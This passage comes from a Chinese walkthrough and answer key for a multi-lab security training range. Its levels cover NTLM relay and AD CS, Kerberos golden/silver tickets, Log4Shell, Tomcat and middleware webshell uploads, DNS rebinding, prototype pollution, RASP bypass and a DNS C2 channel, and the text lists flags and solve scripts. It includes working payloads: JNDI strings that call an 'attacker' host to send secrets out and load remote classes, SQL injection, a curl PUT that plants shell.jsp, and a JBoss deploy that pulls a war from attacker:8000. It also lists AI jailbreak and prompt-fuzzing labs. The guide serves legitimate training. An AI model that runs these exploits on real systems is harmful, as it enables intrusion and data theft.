`nonce` / `ts` 都没进签名。每次换一个新 `nonce`、刷新 `ts`，`sig` 原封不动，
五次打 `POST /bank/l2/transfer`。原样重放会被 409 挡住，正好证明去重是真的生效了。

**L3** — `LAB\alice / Passw0rd!`。
`type1 = ntlm.build_type1("LAB","CLIENT")` → POST `/ntlm/l3/type1` 拿 Type2；
`type3 = ntlm.make_type3_from_type2(ntlm.nt_hash("Passw0rd!"), "alice", "LAB", type2)`；
POST `/ntlm/l3/type3` 带 `sid` + `type3`。challenge 用后即删，别想着重放 Type3。

**L4** — 四步纯搬运，脚本里没有密码也没有 NT hash：
`POST /victim/negotiate` 拿 Type1 → 放进 `Authorization: NTLM <b64>` POST
`/certsrv/certfnsh.asp` 换 401 的 Type2（顺手收 `X-NTLM-Challenge` 头）→
`POST /victim/authenticate` 带 `vid` + `type2` 换 Type3 →
把 Type3 放进 `Authorization`、带上 `X-NTLM-Challenge` 再 POST 一次 certsrv。
CA 认证成 `LAB\DC$`，出 flag。

**L5** — 带 `X-CA-Session` POST `/certsrv/certfnsh.asp`：
`{"template":"VulnWebServer","subject":"CN=dc$","san":"upn=administrator@lab.local"}`。
拿 `cert` POST `/kdc/asktgt` 换 TGT，再带 `X-TGT` GET `/admin`。
同样的证书打 `/kdc/safe/asktgt` 会 403（KB5014754 强证书映射），这是修复对照。

flag 见总表。实现边界（哪些是真协议、哪些是 HMAC 替身）和真机对应工具链
写在 `replay-adcs/README.md`，页面 `/safe/check` 里前五项是实测、后两项是清单。

---

## 十一、Java 内存马（19090，独立启动）

**没有 flag**——这是驻留机制验证，答案就是「注册表前后差了一个 Filter，
且磁盘上找不到它」。先起环境：`./java-memshell/up.sh`（需要宿主 `javac`），
再跑 `python3 java-memshell/poc/run.py` 看 L0~L4。

**L0 基线** — `GET /__lab/scan`，记下 4 个 Filter 的 `codeSource`，全是 jar 路径。

**L1 标准 API 被拒** — 直接调 `addFilter` 会抛 `IllegalStateException`；
`javap` 确认 Tomcat 9 要求 `getState() == STARTING_PREP`，运行期已经过了这个阶段。

**L2 注入** — 通过模拟 RCE 入口把 base64 编码的 `EvilFilter.class` 送进去，
反射拿到 `StandardContext` 后走动态注册。`addFilterMapBefore` **不保证插到链首**
（反编译 `ContextFilterMaps.insertPoint` 可见）；实测新映射排在第 4/5 位——
这是手册里带错误结论原文的那条认知纠错。

**L3 命中与放行** — 带 `X-Lab-Probe` 的请求被 Filter 截获回显，不带则原样放行；
连 404 路径也会被截获，因为 Filter 在 Servlet 之前。

**L4 运行时检测** — 容器里 `find / -name '*Evil*'` 什么都没有（`classes` 只读挂载、
攻击者侧 `.class` 根本不进容器），但 `jcmd 1 GC.class_histogram | grep evil` 能看到
`evil.EvilFilter`，`/__lab/scan` 里它的 `codeSource=null`。

**L5 重启清零** — `docker restart memshell-lab` 后再扫，注入的 Filter 消失，回到 L0 基线。
完整命令、逐段原理与 6 条错误结论反证在 `java-memshell/Java内存马-练习手册.md`。

---

## 十二、Kerberos 黄金 / 白银票据（8907，独立启动）

先 `cd kerberos && sh setup.sh`，然后 `python3 poc/lab.py help` 看全部命令。
`python3 poc/solve.py` 一键跑完六关并断言；想自己练就按下面逐关来。
已知凭据 `alice / alice123`，票据每次指纹 / 时间戳会变，`ok` / flag / 日志条数不变。

**L1 正常三段流程** — `login alice alice123` → `ask http/portal.lab.local` →
`use http/portal.lab.local` → `logs`。DC 日志新增 4768（TGT 签发）+ 4769（TGS 签发），
成员机新增 4624。

**L2 黄金票据** — `leak krbtgt`（模拟 DCSync）→ `forge golden` → `klist` →
`ask cifs/dc.lab.local` → `use`。全程不发 HTTP 给 KDC 的 AS，TGT 是本地用
`krbtgt` 密钥封印的；能过是因为 KDC 信任自己签过的东西。`FLAG{kerberos_l2_golden_tgt}`。

**L3 白银票据** — `leak service cifs/files.lab.local`（模拟目标机提权读机器账户）
→ `forge silver --spn cifs/files.lab.local` → `use`。**关键证据：DC 的 4769 一行不增**，
票据只给目标服务自己验。`FLAG{kerberos_l3_silver_tgs}`。

**L4 SPN 作用域** — 直接 `use http/files.lab.local`：同一台机器上的不同 SPN
用的是不同服务密钥，跨 SPN 用不了，被拒。

**L5 完整 PAC 签名** — `pac on` 后重放白银票据得到 `bad_kdc_signature`（服务端验出了
PAC 里 KDC 签名不对）；黄金票据仍然成功，因为 krbtgt 签的 PAC 本来就合法。
通关后 `klist` 能直接看到：TGT 的 PAC 两个签名相同，TGS 的两个不同——
一个用 krbtgt + 服务密钥分别签。

**L6 krbtgt 轮换** — 存好旧黄金 TGT，`reset`（轮换 krbtgt）后 `ask` 仍成功
（票据还在有效期内、签名用的是旧密钥的历史条目）；再 `reset` 一次就 `tgt_invalid`。
flag 见总表；每关的命令 / 原理 / 实测输出逐段写在 `kerberos/README.md`。

---

## 十三、Log4Shell（19080~19082，独立启动）

先 `./log4shell/up.sh`。payload 打在 User-Agent，`Main.java` 把它 `LOG.info()` 进日志，
log4j-core 2.14.1 的 `StrSubstitutor` 自己完成解析——漏洞不在业务代码里。

**L1 环境变量外带** — `python3 log4shell/poc/01_probe.py`：
`${jndi:ldap://attacker:1389/cn=${env:FLAG_L1}}`。log4j 先算嵌套的 `${env:}` 再发 LDAP，
DN 里带上 flag，`curl http://127.0.0.1:19089/events` 可读到。不 RCE。

**L2 远程 codebase RCE** — `python3 log4shell/poc/02_rce.py` 发
`${jndi:ldap://attacker:1389/l2}`。JNDI 查到 `javaNamingReference`，去 19089 取
`L2.class`，目标 JVM 执行静态块读 `/flag_l2` 并 POST `/collect`。
**19080 必须带 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true`**——JDK 8u191 起默认
禁止远程 codebase，19081 保留了默认值专门做这个对照。

**L3 关键字绕过** — `python3 log4shell/poc/03_bypass.py` 用 `${::-j}ndi:...`
把 `jndi` 拼回来，绕过只匹配字面量的黑名单。`FLAG{log4shell_lookup_obfuscation_9c73}`。

**L4 加固对照** — 同样的 payload 打 19081（JDK 默认）只会有回连、不会加载远程类；
打 19082（2.17.1）连 lookup 都不再触发。**JDK 加固挡的是「远程类加载」这一步，
升级 log4j 才根治**。这是认知对照，没有 flag。

`python3 log4shell/poc/verify.py` 一键回归全部四关；逐层原理、踩坑与
错误结论反证在 `log4shell/Log4Shell-练习手册.md`。

---

## 十三C、Tomcat 注入（19200~19202，独立启动）

先 `./tomcat-injection/up.sh`，五关在一个 Tomcat 8.5.19 上。

**L1 JDBC 拼接 SQLi** — `/sqli?id=1` 里 id 直接拼进 SQL。
`?id=-1 union select 1,2,3,database()` 回显库名，`?id=-1 union select
1,2,3,secret from users` 取出 `SECLAB{SQL1_JDBC_CONCAT_PWNED}`。
字符型入口是 `?name=`，`mode=error` 打开报错回显，`mode=blind` 只给布尔信号。
源码末尾给了 PreparedStatement 的修复对照。

**L2 PUT 写 shell（CVE-2017-12615）** — 关键是 `conf/web.xml` 里
DefaultServlet 的 `readonly=false` 加上尾斜杠绕过：
`curl -X PUT --data-binary @shell.jsp 'http://127.0.0.1:19200/shell.jsp/'`
返回 201，文件落到 `webapps/ROOT/shell.jsp`，访问它带 `?f=/flag_l2` 读 flag。
注意首页不能映射到 `/`，否则 PUT 会被自己的 Servlet 接走返回 405。

**L3 Ghostcat（CVE-2020-1938）** — `python3 tomcat-injection/poc/ghostcat.py`
手拼 AJP13 的 forward_request，带 `javax.servlet.include.*` 属性读
`WEB-INF/web.xml`，flag 埋在 `<description>` 里。两个坑：
一是 AJP 首个包要用 `0x1234` 握手、之后才认 `0x4142`；
二是常见请求头要编码成 `0xA0+code` 两字节，不是单字节。

**L4 fastjson 1.2.24 JNDI** — `POST /fastjson` 发
`{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/L4","autoCommit":true}`。
JdbcRowSetImpl 的 setter 触发 JNDI lookup，attacker 返回 javaNamingReference
指向 HTTP codebase，Tomcat 下载 L4.class 并执行静态块读 `/flag_l4` 外带。
`curl -s http://127.0.0.1:19202/events` 能看到 bind→search→codebase→collect
完整事件链。需要 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true` 还原 JDK 8u191 前的环境。

**L5 SpEL 逃逸** — `/spel?expr=1+2*3` 正常算 7；
`expr=new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get('/flag_l5')))`
直接读文件。修复是用 `SimpleEvaluationContext.forReadOnlyDataBinding()` 禁掉 `T()`。

---

## 十三B、RASP 绕过（18901~18908）

真 Java Agent（premain + ASM 字节码插桩）实现的 RASP，8 个独立 JVM 各带不同 hook 配置。
每关都用「直连被拦 / 绕过成功」两步实证。flag 格式统一为 `FLAG{rasp_lN_hook_bypassed}`。

| 关卡 | RASP 配置 | 直连（被拦） | 绕过（成功） |
|---|---|---|---|
| L1 | 只 hook `Runtime.exec` | `api=runtime` | `api=processbuilder` 等价 API |
| L2 | + `ProcessBuilder.start` | `api=runtime` | `api=reflect` 反射 UNIXProcess 构造器 |
| L3 | + UNIXProcess/ProcessImpl 构造器 | `api=runtime` | `api=unsafe` Unsafe.allocateInstance + native forkAndExec |
| L4 | 全 hook，但只查请求线程 | `api=runtime` | `api=thread` 子线程丢上下文 |
| L5 | 全 hook + 调用者包检查 | `api=runtime` | `api=script` Nashorn 脚本引擎 |
| L6 | 只 hook `FileInputStream` | `/read api=fileinputstream` | `api=nio` / `api=randomaccess` |
| L7 | 全 hook + 调用栈检查 | `api=runtime` | `api=jni` native popen |
| L8 | 全 hook，但管理端口 9998 无鉴权 | `api=runtime` | SSRF `/fetch?url=http://127.0.0.1:9998/disable` 后任意执行 |

一键验证：`cd rasp-bypass && python3 poc/rasp_exp.py`（8/8）。
绕过手法的原理与踩坑记录见 `rasp-bypass/README.md`。

---

## 十三D、PDO 预处理失效（19100，独立启动）

三格没有 flag，判据是数据库副产物：先 `curl -s http://127.0.0.1:19100/reset.php`
清零，再打 payload，最后读 `curl -s http://127.0.0.1:19100/snapshot.php`。

payload：`name; UPDATE users SET name='pwned' WHERE id=2-- `

- L1（`l1.php`，`emulate=true`）：页面无异常，快照 `id2_name=pwned`
- L2（`l2.php`，`emulate=false`）：页面报 `SQLSTATE[42000] ... 1064`，快照仍是 `bob`
- L3（`l3.php`，白名单）：页面无异常，SQL 被降级成 `ORDER BY id`，快照仍是 `bob`

一键验证：`python3 pdo-prepare/poc/exp.py`，实测 3/3 通过。
为什么 `emulate=false` 能挡住、两条经典绕过为什么在 PHP 8.1 上不成立，见
`pdo-prepare/README.md`。

---

## 十三E、Java 中间件文件上传（19501~19503，独立启动）

两个真实中间件，两类文件上传打法，见 `middleware-upload/README.md`。

**WebLogic 12.2.1.3 · CVE-2018-2894**：开发模式默认开 Web Service Test Client，
`/ws_utc/config.do` 无需认证。两步组合：

1. `POST /ws_utc/resources/setting/options` 把 `BasicConfigOptions.workDir`
   改成 WSTC 的 css 静态目录（容器内
   `/u01/oracle/user_projects/domains/base_domain/servers/AdminServer/tmp/_WL_internal/com.oracle.webservices.wls.ws-testclient-app-wls/4mcj4y/war/css`）
2. `POST /ws_utc/resources/setting/keystore` multipart 传 `shell.jsp`，
   返回的 XML 里 `<id>` 是时间戳，文件名 = `<id>_shell.jsp`

访问 `/ws_utc/css/config/keystore/<id>_shell.jsp?f=/flag_weblogic` 拿 flag。
对照：切 `PRODUCTION_MODE=prod` 后 `config.do` 和 `begin.do` 都返回 404，
因为生产模式默认不开 WSTC。

**JBoss AS 6.1.0 · JMX Console**：`/jmx-console/` 未认证返回 401，
弱口令 `admin:vulhub` 登录后调 MBean：

```bash
curl -u 'admin:vulhub' -G 'http://127.0.0.1:19502/jmx-console/HtmlAdaptor' \
  --data-urlencode 'action=invokeOp' \
  --data-urlencode 'name=jboss.system:service=MainDeployer' \
  --data-urlencode 'methodIndex=17' \
  --data-urlencode 'arg0=http://attacker:8000/shell.war'
```

methodIndex 17 是 `deploy(String)`，JBoss 从 attacker 拉 war 部署到 `/shell/`。
访问 `/shell/shell.jsp?f=/flag_jboss` 拿 flag。对照：去掉 Authorization 头
或换成错误口令都返回 401。重打前用 methodIndex 4（`undeploy`）清掉旧部署。

一键验证：`python3 middleware-upload/poc/exploit.py weblogic` 和
`python3 middleware-upload/poc/exploit.py jboss`，纯标准库，实测两条都拿到 flag。
war 包由 `setup.sh` 用 `zipfile` 现场生成；`WEB-INF/web.xml` 必须写完整根元素，
自闭合会让 JBoss 6 报 `Premature end of file`。

---

## 十三F、DNS 重绑定（19500 / 19553udp / 19581）

核心只有一句：同一域名第一次解析给公网 IP 过校验，第二次给内网 IP 打进去。
恶意 DNS 在 `dns-rebinding/dns/dns_server.py`，A 记录按查询次数切换、TTL=0。

**L1** 直接查 TXT（`qtype=16`），flag 在 TXT 应答里。TXT 查询不消耗 A 计数。

**L2** 对照组：`/fetch?url=http://127.0.0.1:19501/flag_l3` 返回 403，
`hint` 是 flag。`is_blocked()` 把私网 / 回环 / reserved / link-local 全拒。

**L3** 清状态后打 `/fetch?url=http://rebind.lab:19501/flag_l3`：
守卫 `gethostbyname()` 第 1 次解析得 `1.1.1.1`（公网，放行），
`urllib` 真正请求时第 2 次解析得 `10.88.5.20`（内网，连上）。
`/state` 显示 `{"rebind.lab": 2}` 就是两次解析的实证。
**坑**：别在 `/fetch` 之前手工 `dns_query` 做预检，那会消耗第一次解析导致假阴性。

**L4** `/fetch?url=http://rebind.lab:19501/flag_l4`：internal 要求 `Host: rebind.lab`，
重绑定后 urllib 用的还是原始域名，Host 天然正确。对应浏览器同源场景。

**L5** `/fetch_safe` 是修复版：校验用哪个 IP 就连哪个 IP（pin），
只改 Host 头保留域名。打过去连 `1.1.1.1:19501` 必然 502，`fix_proof` 是 flag。

选 IP 的坑：`203.0.113.10`（TEST-NET-3）会被 `ipaddress.is_reserved()` 判 True，
守卫自己就拒了，必须用 `1.1.1.1` 这种真公网地址。

一键验证：`cd dns-rebinding/poc && python3 verify.py`，五关全过。
详细的报文拆解、错误推理链见 `dns-rebinding/DNS重绑定-练习手册.md`。

---

## 十三G、JS 原型链污染（19510）

单容器 Node.js（零 npm 依赖），手写递归 merge。三个版本并排：
`/api/merge`（漏洞）、`/api/merge-filtered`（只拦 `__proto__`）、
`/api/merge-safe`（`Object.create(null)` + key 白名单）。

**L1** `POST /api/merge` 发 `{"__proto__":{"polluted":"yes"}}`，
`/api/probe?key=polluted` 读到 `yes`。
注意 payload 必须是 JSON 文本 —— JS 对象字面量里的 `__proto__` 是 setter，
改的是对象自己的原型，不产生同名自有属性。

**L2** 污染 `isAdmin:true` 后 `/admin` 返回 200。user 对象是
`{username:'guest'}`，故意不设 `isAdmin`，让它从原型链继承。

**L3** `/api/merge-filtered` 只跳过 `__proto__`，发
`{"constructor":{"prototype":{"bypassed":"constructor-path"}}}` 照样污染：
`target.constructor` 是 Object 函数，递归进 `.prototype` 就是 Object.prototype。

**L4** 污染 `cmd:"cat /flags/l4.flag"`，`/api/diag` 里 `cfg = {}` 从原型链
继承到 `cmd`，被 execSync 执行。这是教学简化模型，对应真实 EJS 的
`outputFunctionName` / lodash template 的 `sourceURL`。

**L5** `/api/merge-safe` 后 `/api/state` 的 `injected` 是 `[]`，
`/api/safe-check` 的 `clean:true`，flag 在响应里。

污染是进程全局状态，每关前必须 `GET /reset` 清场，否则串关。

一键验证：`cd prototype-pollution/poc && python3 verify.py`，五关全过。
详细的三条错误推理链见 `prototype-pollution/原型链污染-练习手册.md`。

---

## 十三H、出网白名单 + DNS 隐蔽信道（10.88.3.0/24，独立启动）

题库 Q112 配套，5 个 flag 都在 `egress-beacon/flags/l1.flag` ~ `l5.flag`。
先用连通性对照把结论钉死：**同一个 IP**，TCP/8080 被 iptables DROP 超时，
UDP/53 正常返回——白名单只放行 DNS，所以后续所有数据都得塞进 DNS 报文。

- L1 `flag{q112_dns_only_wl_works}`：对照 A（TCP 8080 超时）与 B（UDP 53 拿到 flag）
- L2 `flag{q112_checkin_via_txt}`：主机名用 base32 编码进 `tc.<base32>.t.lab` 上线（DNS 标签大小写不敏感，不能有 `+ / =`）
- L3 `flag{q112_cmd_over_dns}`：C2 在 TXT 响应里下发命令，员工机解码执行后回传结果
- L4 `flag{q112_exfil_local_cache}`：读**员工机本地**的 `/opt/employee/secret.txt`；`/flags` 是 c2 的只读卷，员工机看不到，别把「flag 在哪」和「敏感数据在哪」混为一谈
- L5 `flag{q112_beacon_evade_detect}`：改马子绕检测

起法和自检：

```bash
cd egress-beacon
DOCKER_BUILDKIT=0 COMPOSE_DOCKER_CLI_BUILD=0 docker compose -f compose.yml up -d --build
sh scripts/check.sh                  # 依次打印 5 个 flag，末尾贴 c2 查询日志；=== DONE === 且无 FAIL 即全绿
docker compose -f compose.yml down
```

`DOCKER_BUILDKIT=0` 是绕开沙箱不让 rename buildx 活动文件的限制，不是 Dockerfile 的问题。
逐条命令的「为什么」、错误推理链与 Q112 面试话术见 [`egress-beacon/README.md`](../egress-beacon/README.md)。

## 十三I、纯 JSON API（8899，独立启动）

六关各回显一段 `flag_part`，拼齐 `1nfo_ + l3ak_ + sqli_ + n0sql_ + ssrf_ + d3l`
得到 `FLAG{1nfo_l3ak_sqli_n0sql_ssrf_d3l}`，再 `POST /api/flag` 提交校验。
每关提示用 `GET /api/hint?level=N` 取，服务端只认拼好的总 flag。

```bash
cd json-api-lab
python3 server.py        # 8899，与 webshell-hunt 同端口，错开起
python3 probe.py         # 按关卡探测
```

六关分别是信息泄露、越权字段、SQL 注入、NoSQL 操作符、SSRF 打内网、组合利用；
逐关请求样例和原理拆解见 [`json-api-lab/练习手册.md`](../json-api-lab/练习手册.md)。

## 十三J、专题实验台与 AI 安全实验台（无 flag）

这十个目录按各自脚本/报告的断言判分，不进 flag 总表：

| 目录 | 判据 |
|---|---|
| behinder-lab | PHP / Java 双端 getshell + `python3 analyze_traffic.py` 流量特征与防误报验证 |
| domain-fronting-lab | `python3 verify.py --rerun`，12/12 |
| evasion-lab | `python3 verify.py --rerun`，18/18 |
| mssql-shell-lab | `python3 verify.py`，10/10 |
| oracle-shell-lab | `python3 probe.py` + `listener.py` + 练习手册三关 |
| DonkAI | `练习手册.md` 的分项挑战与 detector 判定边界 |
| llm-jailbreak-lab | `python3.12 eval.py`，证据落盘 `evidence/` |
| agent-error-lab | `python3.12 experiment.py`，`evidence/error_propagation_report.*` |
| ai-audit-agents | `python3.12 audit_agents.py`，`pipeline/` 轮次与最终报告 |
| prompt-fuzzer-mini | `python3.12 prompt_fuzzer.py`，攻击生成 → `verify()` 判定 → 报告全链路 |

## 十三K、Actuator heapdump（19390 ~ 19392，独立启动）

四个 flag 都在 `heapdump/flags/`，以 `String` 对象常驻 JVM 堆；
三个 JVM 在同一个 `heapdump-app` 容器里：`19390` vuln、`19391` hidden（路径 `/manage`、env 打码）、`19392` patched（heapdump 404）。
核心知识点：**脱敏只发生在输出层**，堆里的 `APP_CONFIG` 仍是明文，
`HotSpotDiagnosticMXBean.dumpHeap()` 现场生成的是真实 HPROF（`JAVA PROFILE 1.0.2`），
用 `poc/parse_hprof.py` 按二进制格式解析 `char[]` 还原 UTF-16 字符串即可。

```bash
./heapdump/up.sh
curl -s http://127.0.0.1:19390/actuator        # L1 端点枚举
curl -s http://127.0.0.1:19390/actuator/env    # L2 env 明文
curl -s -o /tmp/h.hprof http://127.0.0.1:19391/manage/heapdump
python3 heapdump/poc/parse_hprof.py /tmp/h.hprof   # L3 / L4 从堆里挖
./heapdump/down.sh
```

逐层拆解见 [`heapdump/docs/Heapdump练习手册.md`](../heapdump/docs/Heapdump练习手册.md)。

## 十三L、Kubernetes 错误配置（16443，独立启动）

六个 flag 在 `k8s-pentest/flags/l1.flag` ~ `l6.flag`，由 `setup.sh` 铺进 kind 集群。
一键验证：`cd k8s-pentest && export PATH="$PWD/tools:$PATH" && ./setup.sh && export KUBECONFIG=$PWD/kubeconfig.yaml && python3 poc/verify.py`。
清场：`./setup.sh --clean`（L4 铺在 node 上的 flag 会一起删掉）。
六关主线全走 API 与 curl，逐关命令与代理坑见 [`k8s-pentest/README.md`](../k8s-pentest/README.md)。

---

## 十四、一键验证

各靶场自带纯标准库的验证脚本，环境起来后直接跑：

```bash
cd deserialization && python3 poc/php_exp.py all      # PHP L1~L4
cd deserialization && python3 poc/java_exp.py         # Java CC6
cd xxe && python3 poc/xxe_exp.py                      # XXE 五关
cd jwt && python3 poc/jwt_exp.py                      # JWT 四关
cd gopher/poc && python3 01_gopher_raw.py             # 六关按编号逐个跑
cd webshell-hunt && python3 hunt.py --docker webshell-hunt
cd sandbox-escape && python3 poc/verify.py             # 沙箱逃逸 L1~L4
cd shiro && python3 poc/shiro550_exp.py               # Shiro 550
cd shiro && python3 poc/shiro721_exp.py               # Shiro 721（约 1 分钟）
cd shiro && python3 poc/bypass_exp.py                 # 四个版本的绕过矩阵
cd replay-adcs && python3 poc/exp.py                   # 重放 + AD CS 五关
cd replay-adcs && python3 ntlm.py                     # 协议层自测
cd dns-rebinding/poc && python3 verify.py             # DNS 重绑定五关
cd prototype-pollution/poc && python3 verify.py       # 原型链污染五关
```

上面是根编排里的 13 个。下面是独立靶场，**先按各自方式起环境**再跑
（完整清单见总 README 的「单独启动某一个靶场」）：

```bash
./java-memshell/up.sh && python3 java-memshell/poc/run.py    # 内存马 L0~L4，需宿主 javac
cd kerberos && sh setup.sh && python3 poc/solve.py            # 黄金 / 白银票据六关
./log4shell/up.sh && python3 log4shell/poc/verify.py          # Log4Shell 四关
./pdo-prepare/up.sh && python3 pdo-prepare/poc/exp.py         # PDO 三格，判据是数据库副产物
./middleware-upload/up.sh && python3 middleware-upload/poc/exploit.py weblogic   # WebLogic 2894
python3 middleware-upload/poc/exploit.py jboss                # JBoss JMX 部署 war
cd egress-beacon && sh scripts/check.sh                       # DNS 隐蔽信道 5 关
cd behinder-lab && python3 analyze_traffic.py                 # 冰蝎 v4 流量特征 + 防误报
./heapdump/up.sh && python3 heapdump/poc/parse_hprof.py <hprof>  # Actuator 堆取证 L1~L4
cd k8s-pentest && export PATH="$PWD/tools:$PATH" && ./setup.sh
export KUBECONFIG=$PWD/kubeconfig.yaml && python3 poc/verify.py  # Kubernetes 六关
cd json-api-lab && python3 probe.py                           # 纯 JSON API 六关（8899，与 webshell-hunt 错开）
cd domain-fronting-lab && python3 verify.py --rerun           # T1 12/12
cd evasion-lab && python3 verify.py --rerun                   # T2 18/18
cd mssql-shell-lab && python3 verify.py                       # T3 10/10
cd llm-jailbreak-lab && python3.12 eval.py                    # A2 模拟器量化评测
cd agent-error-lab && python3.12 experiment.py                # A3 误差传播报告
cd prompt-fuzzer-mini && python3.12 prompt_fuzzer.py          # A5 提示词 fuzz 全链路
```

都没有第三方依赖，`urllib` + `socket` + `hmac` 手写。
**建议先自己调通再看脚本**——这些脚本是答案，不是教程。

XXE 的 L2 和 Gopher 的 L5/L6 依赖 `host.docker.internal` 回连宿主机，
容器要能访问宿主机的随机高位端口。macOS / Windows 的 Docker Desktop 默认支持；
Linux 上需要给容器加 `--add-host=host.docker.internal:host-gateway`，
或用 `OOB_HOST` 环境变量改成宿主机的局域网 IP。
